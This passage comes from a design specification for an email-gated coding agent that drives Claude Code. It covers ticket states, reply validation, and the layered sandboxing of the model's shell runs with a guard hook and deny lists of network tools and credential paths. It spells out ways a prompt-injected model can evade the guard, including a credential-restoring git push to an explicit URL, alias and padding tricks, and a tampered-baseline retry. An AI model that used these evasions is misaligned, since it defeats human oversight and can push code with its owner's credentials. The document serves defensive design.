| `MERGING → RESOLVED` | Merge succeeded and the ticket was updated | Ticket → **Resolved**; Completed Work = raw hours; Remaining Work = 0; final Finish Date; range → `logged`; worktree removed |
| Any non-terminal state except `BLOCKED` → `BLOCKED` | Run error, a shell run that changed anything outside its worktree (at once, no retry), more than `maxReviewRounds` review rounds (step `review-limit`; `RETRY` resets the counter), a failed smoke after `maxFixCycles` fix cycles (step `smoke-limit`; `RETRY` resets the counter), a smoke run that needs the owner (steps `smoke-login`, `smoke-browser`, `smoke-unverified`), an app that cannot be set up or started (steps `app-setup`, `app-start`, `app-port-busy`, after the retries) or not stopped (`app-orphan`, at once), a `CHANGES` reply beyond `maxOwnerChanges` (from `AWAITING_MERGE`), auth expired, reassigned during `MERGING` | Email the owner with the reason; nothing is released; the previous state and failed step are recorded |
| `BLOCKED → <previous>` | Owner replies `RETRY` to the block email | Back to the state it was blocked in, failure cleared, and the event that failed is enqueued again (source `retry`, id `<ticket>:<block nonce>`, so dedupe never swallows a second `RETRY`). The block gate leaves the ticket's other gates open, so a replayed reply to them still validates. |
| Any non-terminal state except `MERGING` and `BLOCKED` → `REASSIGNED` | Owner check failed: the ticket is no longer assigned to the owner | Range released, re-pack; worktree kept `workflow.worktreeRetentionDays` days; email the owner; terminal |

**In M1.** A ticket is blocked when its event fails on the last attempt (step `analyze`, or the event kind, e.g. `gate-reply` when a tracker write at `APPROVE` keeps failing) or is dead-lettered (step `dead-letter`). A failed sync of the agent's clone does not block during the first day of an outage: it pauses the worker instead (see Analyze); after that it blocks with step `sync-repo`. An event that fails its last attempt (or is dead-lettered) on a ticket that is already `BLOCKED`, is terminal, or is unknown is **abandoned**: the owner gets an `Event abandoned` notice and the log has `event.abandoned`, but no new `RETRY` gate opens (the existing block gate, if any, still works). Blocking opens a `block` gate: an email whose subject carries the gate token, so `RETRY` is validated like any reply (`ticket-agent reply <id> RETRY` with the local mailbox). A block email that fails to send is sent again on the next tick. A valid reply the ticket cannot take now (e.g. `APPROVE` while `BLOCKED`) is answered with a notice saying it was not applied and why.

**In M2.** Each phase is an inbox event of kind `phase` (`{ticketId, phase}`, source `workflow`, id `<ticket>:<phase>:<nonce>`), enqueued in the transaction that moves the ticket, so a transition and its next event commit together. A phase event whose ticket is no longer in the phase's state is skipped. Every phase first checks that the ticket is still the owner's. A phase failure is a PhaseError with a step (`implement`, `review`, `fix`, `worktree`, `guard`, `sync-repo`, `isolation`, `orphan`, `shell-isolation`) and goes through the M1 retry, `BLOCKED` and `RETRY` flow; a PhaseError marked `blockNow` (an isolation violation, a guard that does not work, a shell run whose process could not be killed, a shell phase outside sandbox mode, an unusable branch name) blocks on its first attempt, since retrying cannot help. The worktree's creation needs a fresh sync the first time, so a failed fetch there is a repo outage like the analysis's; later phases reuse the recorded branch and need no network.

**In M3.** `smoke` is a new `phase` event (`{ticketId, phase: 'smoke'}`), enqueued with `REVIEWING → SMOKE_TESTING`, by a `RETRY` of a smoke block, and at startup (below). New PhaseError steps: `smoke`, `smoke-login`, `smoke-browser`, `smoke-unverified`, `smoke-limit`, `app-setup`, `app-start`, `app-port-busy`, `app-orphan` (see [Smoke test (M3)](#smoke-test-m3) for which block at once). **Startup (resolves open item 29):** after `releaseClaims`, every ticket in `SMOKE_TESTING` with no unprocessed `phase` event gets a smoke event (id `<ticket>:smoke:<nonce>`, logged `ticket.smoke-resumed`). That covers the tickets M2 parked there and any a crash left without an event; checking for a pending event first keeps repeated restarts from piling up duplicates.

**Inside `MERGING`.** Steps run in order and are idempotent. Each step first checks whether it is already done (PR merged? state already Resolved? hours already logged?). If a step fails after the merge succeeded, the ticket goes to `BLOCKED` with the failed step recorded, and `RETRY` continues from that step. It never merges twice. A reassignment detected here goes to `BLOCKED`, not `REASSIGNED`, because the merge may already be done and the owner must decide.

### Concurrency

- One active `claude -p` run at a time (one worker per inbox).
- A ticket waiting at a gate does not block the worker. The next ticket can be analyzed meanwhile.
- Each ticket gets its own git worktree, so tickets never share a working tree.
- Scaling to N workers means N concurrent runs over the same SQLite store and ledger. Do it only when the owner's approvals stop being the bottleneck.

## Gates and the email protocol

Gate emails go **from the owner's mailbox to itself**. Until the Graph adapter exists, the **local mailbox** stands in for it (see below).

### Local mailbox

`mailbox.adapter = "local"` implements the same port with files under `data/<owner-hash>/mailbox/`. Every gate email and notification is written to `outbox/` as `.html` (open it in a browser) plus a `.json` with its ids; the log line `mailbox.local-sent` names the file. The owner answers with:

```sh
node dist/main.js reply <work-item-id> APPROVE
node dist/main.js reply <work-item-id> - < answers.txt     # multi-line answers from stdin
```

`reply` writes the reply to `replies/` the way an email client would (In-Reply-To the gate email, same conversation, the gate subject with its token, from `owner.email`), and the running agent picks it up on its next worker tick (15 s). The reply then goes through the same [reply validation](#reply-validation) and keywords as real mail, so switching to Graph changes only the adapter. The local mailbox cannot search related threads; the analyze phase gets none.

| | Gate 1 — Estimate | Gate 2 — Merge | Block |
|---|---|---|---|
| Subject | `[Ticket Agent] #<id> Estimate — <title> [tok:<nonce>]` | `[Ticket Agent] #<id> Ready to merge — <title> [tok:<nonce>]` | `[Ticket Agent] #<id> Blocked — <reason> [tok:<nonce>]` |
| Body | Summary, approach, estimate in hours, **proposed range**, open questions, risks, sources read | PR link, review rounds, smoke-test screenshots, hours and **range to log** | What failed, the last run's output, how to fix it |
| Accepted replies | `APPROVE` · `APPROVE slot=...` · free-text answers · `REJECT <reason>` | `APPROVE` · `APPROVE hours=<n>` · `APPROVE slot=...` · `CHANGES <text>` | `RETRY` |
| Language | `language.owner`; keywords also accepted in that language | same | same |

### Reply validation

The gate email itself is in the same mailbox, the same conversation and carries the same token, so it must never be read as a reply. The orchestrator accepts a message only if **all** of these hold:

1. Its `internetMessageId` is not the gate email's own id, and its `In-Reply-To` or `References` header contains the gate email's `internetMessageId`.
2. Same Graph `conversationId` as the gate email.
3. Sent from `owner.email`. For mail from outside the tenant, it must also pass SPF/DKIM (`internetMessageHeaders`). Self-sent mail inside the tenant may carry no such headers; see open item 11.
4. Its subject still carries the gate's `tok:<nonce>`.
5. The gate is still open (each nonce is consumed once).
6. The **first non-empty line of the new text** (Graph `uniqueBody`, which excludes the quoted gate email) starts with an accepted keyword, or is free text where the gate allows it (Gate 1 answers).

Sending is **at least once**: the gate row is written first, the email sent, then the gate marked sent. A crash between the send and the mark makes the replay send the email again, so the owner may receive the same gate twice, and the gate then points at the **second** email: a reply to the first copy fails rules 1–2 and is ignored (logged). Answer the newest copy. With the local mailbox this cannot bite, since `reply` always answers the gate as recorded. For the Graph adapter, open item 25. Once a gate is marked, a later mark never overwrites it. Gate-reply transactions (`APPROVE`, `REJECT`, answers) consume the gate and move the ticket with guarded updates; if either matches nothing (the gate was consumed or the ticket moved meanwhile), the transaction throws and rolls back, so no reservation or release of a lost race is committed.

Gate email bodies show reply examples in a quoted, non-parseable form (e.g. `«APPROVE»`). Anything that fails a rule is ignored and logged. A first word that is almost a keyword (`Approved`, `rejected:`, `Aprobado`) is refused with a notice instead of being taken as free-text answers, so a typo never triggers a paid re-analysis. Gate 1 accepts at most `workflow.maxAnswerRounds` answer rounds (default 3); after that the owner is told to `APPROVE` or `REJECT`. Each gate and each reply is read in its own error boundary: one unreadable gate or malformed reply file never stops the others, and the local mailbox skips (and logs once) a reply file without the expected shape.

## Phases (each one is a `claude -p` run)

| Phase | Inputs | Output (structured JSON) |
|---|---|---|
| Analyze | Work item + user story, related mailbox threads, project repo code, Figma frames, `stack.summary` | `{summary, estimateHours, approach, questions[], risks[], sources[]}` |
| Implement | Work item, approved analysis, the owner's answers, `stack.summary`, `stack.testCommands`, branch and base | Commits on the ticket branch; `{summary, unresolved[]}` |
| Review | Work item, approach, `git diff <base>...HEAD` (cut at 60 000 chars) and its stat, results of `stack.testCommands` run by the orchestrator | `{findings[]}`, each `{severity, file, line, summary}` |
| Fix | Blocking findings and failing tests (M2); failed criteria and blocking smoke issues (M3) or Gate 2 `CHANGES` text (M4) | Commits; `{summary, unresolved[]}` |
| Smoke test (M3) | Work item, acceptance criteria of the ticket and its parent story, approved approach, review summary, `app.smoke.baseUrl`; app started by `AppRunner` from the ticket's worktree | `{passed, stopped, criteria[], issues[], screenshots[]}`; see [Smoke test (M3)](#smoke-test-m3) |
| Open PR | Branch, analysis, review summary | PR URL (the model may create the PR, never merge it) |

Common flags: `--output-format json --permission-mode dontAsk --allowedTools <rules> --disallowedTools <tools> --setting-sources "" --settings <deny rules, guard hook, no attribution> --strict-mcp-config --max-turns <workflow.maxTurns.phase>`, the prompt on stdin, and `--json-schema` for phases with a structured result. Smoke-test runs add `--chrome` (whether it works together with `--strict-mcp-config` and `--setting-sources ""` is open item 33). The `--settings` JSON also sets `attribution` to empty and `includeCoAuthoredBy` to false: by default Claude Code tells the model to end commit messages with a `Co-Authored-By: Claude` trailer (seen live), and commits in the project repo carry no AI attribution.

**Model runs read only their working directory** (with their file tools; the implement and fix runs also have a shell, confined only in layers: see [Shell runs](#shell-runs-layered-isolation)). Ticket text is untrusted (prompt injection), and the model's output reaches gate emails, so every run is confined:

- File tools are never allowed bare. Each one is passed as `Tool(//<abs cwd>/**)` (e.g. `Read(//Users/x/ws/clone/**)`; on Windows `Read(//c/ws/clone/**)`), one argv element per rule, with symlinks in the cwd resolved. Anything outside the cwd is denied by `dontAsk`.
- `--setting-sources ""`: no user, project or local settings are loaded. User settings can pre-allow reads anywhere (e.g. `Read(//Users/<me>/**)`, `additionalDirectories`), and the project's settings come from the untrusted repo. Only `--settings` and managed policy apply.
- Every run, whatever the phase, disallows `PowerShell`, `WebFetch` and `WebSearch`, and every run except implement and fix also disallows `Bash` (also with a specifier); see [Shell runs](#shell-runs-layered-isolation) for those two. Every run also gets deny rules for `Read`, `Edit`, `Write`, `Grep` and `Glob` on the whole `data/` directory, the config file, and the runner user's credentials: `~/.ssh`, `~/.claude`, `~/.config/gh`, `~/.config/git`, `~/.git-credentials`, `~/.gitconfig`, `~/.aws`, `~/.azure`, `~/.netrc`, `~/.npmrc`, and on Windows also `~/_netrc`, `%APPDATA%\GitHub CLI` and `%USERPROFILE%\.claude`. The run's cwd may not contain characters that change what a rule matches: `,`, `(`, `)`, newlines, and the glob characters `* ? [ ] { }`. They are derived from the home directory and the environment, never a hard-coded user, and hold even if a later phase widens its allow rules.
- A run is bounded by `agent.runTimeoutMinutes`. On timeout the whole process tree is killed (Windows: `taskkill /PID <pid> /T /F`, spawned directly, never through a shell or PowerShell; POSIX: the run's process group) and the failure says "timed out after N min". The result subtype (e.g. `error_max_turns`) and `timedOut` go to the run record, the log and the error. Every started run is recorded as finished, even when the runner itself throws. Model stderr reaches errors and emails only as a short redacted excerpt.
- Every run (from M2) has the PreToolUse guard hook wired through `--settings`, and its environment comes from `modelEnvironment`: no credential variables (`GH_TOKEN`, `GITHUB_TOKEN`, `GH_ENTERPRISE_TOKEN`, `AZURE_DEVOPS_EXT_PAT`, `SYSTEM_ACCESSTOKEN`, `NPM_TOKEN`, cloud keys, `SSH_AUTH_SOCK`, `GIT_ASKPASS`, and any `*_TOKEN`, `*_PAT`, `*_SECRET`, `*_PASSWORD`, `*_API_KEY` except Claude Code's own `CLAUDE_*` / `ANTHROPIC_*`), plus the `env:` secrets `scrubbedRunner` already removes.
- A run whose working directory overlaps `data/` or the config, or whose path contains a comma, parenthesis, newline or glob character, is refused before anything is spawned.

Verified live on macOS with real `claude -p` runs and canary files. With bare `Read,Grep,Glob` and the user's settings loaded, the model read canaries in a sibling directory and in `$HOME`. With cwd-scoped rules and `--setting-sources ""`, Read, Grep and Glob were refused for both canaries and for `data/`, while Read, Grep and Glob inside the cwd still worked, including in a cwd with a space.

**Analyze (M1).** Tools `Read`, `Grep`, `Glob` only; working directory the agent's own clone, freshly synced to `<remote>/<baseBranch>` (the prompt names the commit). The workflow refuses to start without `codeHost.git.remote` and `codeHost.clone.url`. A failed sync fails the event with step `sync-repo`, before any model run, and is treated as an outage of the code host, not a failure of the event: the event gets its attempt back and is held, and for 1, 5, 15, then 60 minutes after each consecutive failed sync the worker claims only events that need no git (gate replies, and `RETRY` re-enqueues of gate replies; an `answers` reply that does reach a sync and fails is just postponed again). Meanwhile it logs `worker.paused` with reason `repo-unavailable` and the heartbeat shows it; when the pause passes it logs `worker.resumed` and tries the sync again. The outage ends (`worker.repo-available`) once a sync works, or once no event waits for a sync any more (each was completed without reaching one, e.g. after a reassignment, failed for another reason, was blocked or was dead-lettered), so a later outage starts afresh. The owner gets a notice once the outage passes an hour, then once a day while it lasts. After a day (`repoOutageGiveUpMs`) the refunds stop: a permanent cause (wrong base branch, revoked credential) must not loop, so each event fails normally, burning attempts, and on its last attempt its ticket goes to `BLOCKED` with step `sync-repo`, behind a `RETRY` gate. A failed or malformed run (checked against the schema) fails the event; on the last attempt the ticket goes to `BLOCKED` with step `analyze` and the owner gets a block email. Answers at Gate 1 resume the same session (`--resume`). Each round (a new ticket, an answer round) clears the stored analysis when it starts; a replay that finds this round's analysis stored but no gate opened reuses it instead of paying for another run. While the Claude login has a problem (not logged in, expired, not claude.ai, unreadable), the worker claims no event, so nothing burns attempts; it logs `worker.paused` once and resumes by itself.

**Implement, review and fix (M2).** <a id="implement-review-and-fix-m2"></a>

| Aspect | Decision |
|---|---|
| Worktree | `workspace/<owner-hash>/worktrees/<ticket-id>`, from the agent's clone. The branch is `codeHost.git.branchPattern` with `{id}` and `{slug}` (the title as lowercase ASCII words joined by `-`, accents dropped, at most 40 chars, `ticket` if empty); a result that is not a safe branch name blocks the ticket. Created with `worktree add --no-track -b <branch> <dir> <base>`, so the branch has no upstream. Idempotent: an existing worktree whose top level is that folder, whose common dir is the clone's `.git` and whose HEAD is the branch is reused; anything else in that folder (no `.git`, another branch, another repository) is removed (only inside `worktrees/`) and the worktree added again on the existing branch, so no commit is lost. |
| Base | The **current** `<remote>/<baseBranch>` when the worktree is first created (one fetch), not the commit the analysis read: an analysis can be days old, and a branch that starts behind only moves the conflicts to the PR. The branch and base commit are recorded on the ticket (`branch`, `base_commit`) before the worktree is added, and every later phase and replay reuses them; reviews diff against that base. |
| Sessions | Implement, review and fix each start a **fresh** session; nothing resumes the analysis. Claude Code keeps sessions per working directory, and the analysis ran in the clone, not the worktree. Each prompt carries what the phase needs (ticket, approved analysis, the owner's answers, findings), and a fresh review is independent of the implementer's reasoning. |
| Implement | Tools `Read`, `Edit`, `Write`, `Grep`, `Glob` scoped to the worktree, and `Bash`; cwd the worktree; `workflow.maxTurns.implement`; bounded by `agent.implementTimeoutMinutes` (default 90; builds and tests take longer than an analysis). The prompt has the work item, the approved summary, approach and risks, the owner's Gate 1 answers (stored with their text from M2 on), `stack.summary`, `stack.testCommands`, the branch and base, and the rules (work and commit only here, no push/fetch/branch switch/config/remote changes, no network beyond installing the packages the build needs, run the tests, leave nothing uncommitted). The model commits. After the run, failed or not, the orchestrator verifies the worktree (below). A verified run records `implementedHead`; the replay of a run interrupted after commits tells the next attempt to continue from them. |
| Verification | Against a **trusted state** of the clone (table `clone_trust`: every ref, the clone's HEAD, and its **whole** `git config --local --list`), taken at the first sync after the clone was created and updated only by the orchestrator: after a sync (the base's remote-tracking ref and the clone's checkout only) and after every run whose verification found no isolation problem (the state after it). Before a shell run the orchestrator proves the guard works (`checkGuard`: the hook must deny `git push` with exit 2 and allow `git status` with 0; otherwise blocked, step `guard`) and compares the clone with the trusted state; around the test commands too, which run model-written code (and the ticket branch must not move during them). After a shell run, failed or aborted alike: **isolation** (HEAD still the ticket branch; every other ref unchanged, base included; the clone's checkout at the same commit and clean; the whole local config unchanged, so aliases, `core.fsmonitor`, `core.pager`, diff drivers, filters and the like count; the push URL still blocked) and **work** (the base commit still an ancestor; HEAD moved past where the run started; no uncommitted change to a tracked file). Untracked files that are not ignored are then removed (`git clean -fd`, no `-x`, logged as `worktree.untracked-removed` with up to 20 names), after the run and again after the test commands, so tests and review see exactly the commits; the review prompt lists them as "left uncommitted and removed", so a forgotten `git add` shows up as a finding or a failing test. An isolation difference blocks the ticket at once (step `isolation`, `worktree.isolation-violated`, with the changed config keys but never their values) and tells the owner what to inspect; an aborted run (shutdown) that shows one is blocked too. A RETRY of an `isolation`, `guard`, `orphan` or `shell-isolation` block re-syncs the clone (fetch and push block) and compares it with the trusted state again before any run, so a tampered clone never becomes the baseline. A run whose process could not be killed blocks at once (step `orphan`): it may still be writing in the worktree. A work failure is retried like a failed run. New refs (e.g. a stash) are only logged, except under `refs/replace/`, `refs/notes/` and `refs/original/`, which are isolation problems. **A new clone starts a new baseline:** whenever `AgentClone.ensure()` creates the clone (the first time, after the owner removed the folder, or when it re-clones a half-made one), the stored trust is cleared in that code path (`clone.trust-reset`) and the end of that sync takes a new one, so no ticket stays blocked on refs that went with the old clone; no separate reset command is needed. A ticket whose recorded branch no longer exists then fails at the `worktree` step at once ("the ticket branch was lost when the clone was re-created", `worktree.branch-lost`) instead of a branch silently re-made from the old base; its `RETRY` clears the ticket's branch, base commit, work state and review rounds and starts implement again from the current base. The comparison before a sync fails closed: a clone that cannot be read goes on to the sync only when it is missing (no `.git`) or half-made by `AgentClone`'s own rule (logged `clone.missing-before-sync`), since the sync then clones it again and starts a new baseline; any other unreadable clone (e.g. a `HEAD` pointing nowhere, which could hide a planted `filter.*.smudge` that the checkout would run) blocks with step `isolation` before any fetch. `branchExists` treats only `rev-parse --verify --quiet` exit 1 as a missing branch; any other failure is a retryable `worktree` error, never a lost branch. A local failure to read the clone after a successful sync is a `worktree` failure, not a repo outage. |
| Review | No shell: `Read`, `Grep`, `Glob` in the worktree; `workflow.maxTurns.review`; `agent.runTimeoutMinutes`. Before the run the orchestrator runs each `stack.testCommands` entry in the worktree (`/bin/sh -c`, or `cmd.exe /d /s /c "<line>"` passed verbatim on Windows, never PowerShell), bounded by `workflow.testTimeoutMinutes`, in the model environment plus `CI=true` (so runners do not wait in watch mode), keeping a redacted 3 000-char tail of the output. The prompt gets the diff, its stat and the results; `--json-schema` returns `{findings[]}` with severity `blocker`, `major`, `minor` or `nit`. **Clean** = no finding at or above `workflow.reviewBlockingSeverity` (default `major`) and every test passed (no configured command counts as passed). The review is stored with the HEAD it looked at; a replay on the same HEAD reuses it instead of paying again, except after a fix that left that HEAD unchanged (`fixedHead` equal to it, cleared by every new review): then the tests and the review run again, and the round counts as usual, so the loop still ends at `review-limit`. A single review run replaces the "reviewer subagents" of the first draft (open item 30). |
| Fix | Like implement (shell, verification, timeout, turns), with the blocking findings and the failing tests' output in the prompt, and `fixFrom` (HEAD when the fix started, stored once) as the commit the fix must move past; a finding the model judges wrong goes to `unresolved`. A review fix with no blocking finding (only failing tests) need not move past `fixFrom`: the tests may have failed for a cause outside the code (tooling, network, configuration outside the repository), which the prompt tells the model not to work around, so a run that leaves no commit (and no uncommitted change, every isolation check as usual) is accepted (`fix.no-change`, `fixedHead` = the unchanged HEAD). A fix with blocking findings, or a smoke fix, still fails without a new commit. Then REVIEWING again. Rounds with findings are counted on the ticket (`review_rounds`, incremented in the transition); a review with findings after `workflow.maxReviewRounds` rounds blocks the ticket with step `review-limit` and a summary of the last review; `RETRY` resets the counter and replays the review, which reuses the stored result. `maxFixCycles` stays for smoke failures (M3). |
| Done | A clean review sends the owner a "Review clean" notice through the mailbox port (kind `review-clean`): branch and base, worktree path, the commits, rounds, the remaining findings below the threshold and the tests with durations; sandbox runs say nothing was pushed. Notice first, then `REVIEWING → SMOKE_TESTING`: a crash in between sends it twice rather than not at all; a failed send is logged (`notify.failed`) like every notice, and the ticket still moves on (the worktree and the stored review keep the result). The ticket waits in `SMOKE_TESTING` until M3 adds the smoke phase. No push, no PR, no tracker write beyond M1's. **From M3** the clean review enqueues the smoke phase in the transition's transaction instead, and the "Review clean" notice is no longer sent: its content (branch, commits, rounds, remaining findings, tests) moves into the "Smoke passed" notice, so a ticket that loops through smoke failures does not mail the owner after every clean review (*Start quiet*). |
| Records | Every run is a `runs` row and a line in the ticket's JSONL log (phase, branch, HEAD for reviews, exit, subtype, turns, cost), like analyze. `tickets.work` keeps `implementedHead`, `review`, `fixFrom` and `fixedHead` for replays. |

#### Shell runs: layered isolation

Implement and fix get `Bash` (the owner's decision: they must build, run tests and commit), with the ticket's worktree as cwd. A shell breaks M1's "reads only its cwd": it can `cd` anywhere, and the permission rules that confine the file tools do not apply to what a command touches. Isolation is therefore layered, and no layer is the only one:

1. **The shell only where needed.** `Bash` is pre-allowed only in implement and fix runs (`allowShell`); every other phase keeps it in the disallowed set, and `PowerShell`, `WebFetch` and `WebSearch` stay disallowed in every phase. `runClaude` refuses a shell run without the guard.
2. **The git-level push block: stops accidental and plain pushes, not a hostile model.** The clone's push URL is `no-push://disabled`, re-applied and read back on every sync, with other remotes and URL rewrites removed. Model runs (and the test commands, which run model-written code) get `GIT_CONFIG_COUNT=1`, `GIT_CONFIG_KEY_0=credential.helper`, `GIT_CONFIG_VALUE_0=` (an empty helper resets the list git collected from system, global and local config, URL-specific helpers included, so no credential manager or `gh` helper answers), `GIT_TERMINAL_PROMPT=0`, `GCM_INTERACTIVE=never`, `GIT_SSH_COMMAND=ticket-agent-no-ssh` (a program that does not exist), and no token variables. In sandbox mode (and in all of M2) the orchestrator never pushes either. Both halves live where the model can reach them: `GIT_CONFIG_COUNT=0` (or `env -u`) brings the user's global credential helper back (osxkeychain on the Mac, Git Credential Manager on the runner), and a push to an explicit URL never consults the push URL.
3. **The PreToolUse guard hook**, `hooks/pretooluse-guard.mjs` (rules in `hooks/lib/guard.mjs`, plain Node, no dependencies, about 0.1 s per call), wired through the per-run `--settings` with matcher `*` (`--setting-sources ""` loads no other hooks) and run by the orchestrator's own `node` (`"<node>" "<script>"`, forward slashes, so Git Bash and `cmd.exe` read it alike). Its configuration comes in `TICKET_AGENT_GUARD` (JSON: root, whether Bash is allowed, ticket branch, base and protected branches, remote, protected paths: `data/`, the config file and `credentialPaths()`, home). It denies (exit 2, reason on stderr): `PowerShell`, `WebFetch`, `WebSearch`; `Bash` outside implement and fix; in Bash, `git push` (also with global options, behind `env`/`xargs`/`sh -c`, and as `git`,`push` inside interpreter strings), `fetch`, `pull`, `clone`, `ls-remote`, `config`, `credential*`, `worktree`, `update-ref`, `symbolic-ref`, `replace`, `filter-branch`, `submodule`, `remote add/set-url/remove/rename/...`, `branch -D/-m/-c/-f/...`, `checkout`/`switch` to another branch (base, protected, `<remote>/...`, a sha, `-`, `-b`, `--detach`), `git -C`/`--git-dir`/`--work-tree` outside the worktree, `git -c` / `--config-env` of any key except display ones (`core.pager=cat`, `core.quotepath`, `color.*`, `user.name`, `user.email`, `advice.*`), since `alias.*`, `core.fsmonitor`, `diff.external` and many more run programs; `bundle`, `http-push`, `http-fetch`, `daemon`, `send-email`, `imap-send`, `receive-pack`, `upload-pack`, `upload-archive`, `request-pull`, `fast-export`, `remote show`, `remote-*` helpers, and the dashed `git-<sub>` forms of every denied subcommand; a denied subcommand is looked for in every word after `git`, not only the one taken as the subcommand, so an unknown global option with a value (`git --attr-source HEAD push`) cannot shift it (a quoted multi-word argument such as a commit message is one word; a bare word such as `git log --grep push` is denied); any mention of `GIT_CONFIG_*`, `GIT_DIR`, `GIT_WORK_TREE`, `GIT_SSH*`, `GIT_ASKPASS` and similar git environment variables, of `credential.helper` or `credential-`; any command with both a variable or command expansion and the word `push`; `cd`/`pushd` to the home directory (bare `cd`, `~`, `$HOME`, `%USERPROFILE%`), a home reference together with a credential leaf name (`.ssh`, `.claude`, `.config/gh`, `.git-credentials`, `.aws`, `.azure`, `.netrc`, `.npmrc`), and a glob right under a home reference (`~/.ss?/id_rsa`); a command longer than 8000 characters, unread; whole spelling families no per-word check can follow: line continuations (a backslash before a line break), brace expansion (`{a,b}`, `{a..b}`; `HEAD@{1}` and `{ cmd; }` stay allowed), control characters, ANSI-C and locale quoting (`$'...'`, `$"..."`), and any expansion (`$x`, `${...}`, `$(...)`, backticks, `<(...)`) in a command that also names `git`, a denied git subcommand or a denied program as a whole word (so even `echo $HOME && git status` is denied); a glob in a program word (`/usr/bin/g?t push`) or in a git argument that could become the subcommand (`git fe?ch`), programs that run text as code (`eval`, `alias`, `builtin`, `source`, `.`), and `xargs` feeding git or a denied program; the programs `gh`, `hub`, `az`, `curl`, `wget`, `Invoke-WebRequest`/`iwr`, `Invoke-RestMethod`/`irm`, `nc`/`ncat`/`netcat`, `socat`, `telnet`, `ftp`, `ssh`, `scp`, `sftp`, `rsync`, `powershell`, `pwsh`; any command mentioning a protected path (absolute, both slash styles, Git Bash `/c/...`, `~/`, `$HOME/`, `%USERPROFILE%\`); and `Read`, `Edit`, `Write`, `Grep`, `Glob` outside the worktree or on a protected path (the M1 deny rules stay too). Windows: case-insensitive, both slash styles, `.exe` suffixes. It **fails closed** wherever its process runs: no or malformed configuration, malformed input, an import or rule error, an uncaught exception, and a watchdog that denies after 5 s (the rules run in a worker thread, so the watchdog fires even if they never return; every pattern is also linear, after a review found a cubic one that 6000 spaces of padding pushed past the hook timeout, which allowed the call). Two cases stay fail-open, and Claude Code decides them: Claude Code killing the hook at its own timeout (30 s, set by the orchestrator), and node not starting at all; `checkGuard` covers only the second, and only at the start of each shell run. The hook command quotes node's and the hook's paths as they are, so startup refuses either path if it contains `"`, `$`, `` ` `` or `%`. Not denied, on purpose: `npm install`, `npx`, `pip install` and the like, which a build needs; so **the network stays reachable** through package managers and any interpreter.
4. **Verification against the trusted state** (above): before every shell run, around the test commands, and after every shell run, refs, the clone's checkout, its whole local config, the push URL and the ticket branch are compared with the clone's trusted state; a difference blocks the ticket at once, and RETRY re-syncs and compares again. It sees local changes only: a push to an explicit URL leaves nothing behind in the clone.

**The orchestrator's own git** in the clone and the worktrees (sync, worktree, status, log, diff, verification) runs with `-c core.fsmonitor=false -c core.hooksPath=<workspace>/.no-hooks` and `GIT_CONFIG_NOSYSTEM=1`, and its diffs with `--no-ext-diff --no-textconv`, so nothing a model wrote into the shared `.git` runs there. Other config that runs programs (aliases, filters, `core.sshCommand`, ...) is caught by the comparison with the trusted state, which also runs before every sync: the fetch is the one orchestrator git call that uses the owner's credentials (the global helper, by design: the agent's clone is fetched as the owner), and it only runs once the clone's whole local config has been verified unchanged.

**What each layer stops.** The push URL and the model environment stop accidental and plain pushes. The guard stops plain attempts and, best effort, the obvious evasions: it also denies any command that mentions `GIT_CONFIG_COUNT`, `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`, `credential.helper` or `credential-`, and any command that has both a variable or command expansion (`$x`, `${x}`, `$(...)`, backticks) and the word `push` (so `npm run push-docs $X` is denied too; `git status` is not). **Neither stops a model that resets its own environment and hides the command**, for example `g=git; GIT_CONFIG_COUNT=0 $g push https://example.com/r.git HEAD:refs/heads/x` written into a script file and run, or built inside `python -c`: the guard cannot read the script, the environment reset restores the credential helper, and the explicit URL skips the push URL. That is a push with the owner's credentials. Only an OS boundary closes it: running model runs as a separate OS user (open item 28). Until then shell phases run only with `"sandbox": true`, under the owner's supervision (the owner's accepted residual risk); with `"sandbox": false` the workflow refuses implement and fix (the ticket is blocked at once with step `shell-isolation`, naming item 28) and startup logs `workflow.shell-phases-disabled`.

**The hook is best-effort.** It matches command text. A determined shell evades it: an interpreter (`python -c`, `node -e`) building a command the patterns do not spell out, a script the model wrote and then runs, an alias, an unusual spelling of a path (a glob of the absolute home path such as `/U*/dev/.s*`, a path built in a variable), network access through a package manager or an interpreter, or a plain read of any unprotected file outside the worktree (seen live: a sibling directory was readable). That is why the other layers exist, why the shell phases run only in the worktree with verification after, and why the shell is not given to analyze or review, which read the untrusted ticket first. **Residual risk:** the shell runs as the owner's Windows user. A prompt-injected model that sets out to can reach whatever that user can read, and re-enable credentials and push (layer 2 lives in its environment and in the clone's config, both of which it can change; verification catches config changes after the fact and refuses to run on them again, and a push to an explicit URL not at all), and it can reach the network through package managers and interpreters. Running model runs as a separate OS user is open item 28, required before shell phases run outside sandbox mode.

**Verified live on macOS** (Claude Code 2.1.337, git 2.56.0, model `haiku`, in a scratch directory with a bare upstream, an agent clone with the push block and a ticket worktree): (a) with `--setting-sources ""`, the guard hook from `--settings` fired: `git push upstream HEAD` and a `cat` of a canary in a protected directory outside the cwd, and of the `data/` stand-in, were denied by the hook, and the result listed them in `permission_denials`; through the real `runClaude` code path (`dist/`), `git checkout develop` was denied as well; (b) a direct `git push` from the worktree with the model environment, with no hook, failed in git (`remote helper 'no-push' aborted session`, exit 128), also to another branch and over an ssh URL (`cannot run ticket-agent-no-ssh`); a credential helper planted in the clone's config (generic and URL-specific) answered without the model environment and did not with it; a model run without the hook also failed to push at the git level; (c) Bash in the worktree ran `echo`/`ls` and `git add` + `git commit` on the ticket branch, and the upstream was unchanged. Also seen: Bash could `cat` an unprotected file in a sibling directory (the documented limit), and Claude Code tells the model to add a `Co-Authored-By` trailer to commits unless `attribution` is set empty in the settings (now done). **Found afterwards** (by review, reproduced on the Mac): the push block is bypassable from the model's own shell. `GIT_CONFIG_COUNT=0` brought back the global credential helper (osxkeychain), a push to an explicit URL skipped `no-push://disabled`, and the guard as it was then allowed `g=git; $g push https://example.com/r.git HEAD:refs/heads/x`. The guard now denies those spellings (above), but a script file or interpreter still hides them, so layer 2 is documented as stopping accidents, not a hostile model, and shell phases are gated to sandbox mode until item 28. A second review found more: a cubic pattern in the guard (6000 spaces of padding took about 36 s, past the hook timeout, and the call was allowed), `git -c alias.p=push p <url>` allowed, and a RETRY after an isolation block that took the tampered clone as the new baseline; all three are fixed (linear patterns, a length cap and a watchdog; a `-c` allowlist; the trusted state). Still to verify on the Windows runner: open item 27.

#### App runner (M3)

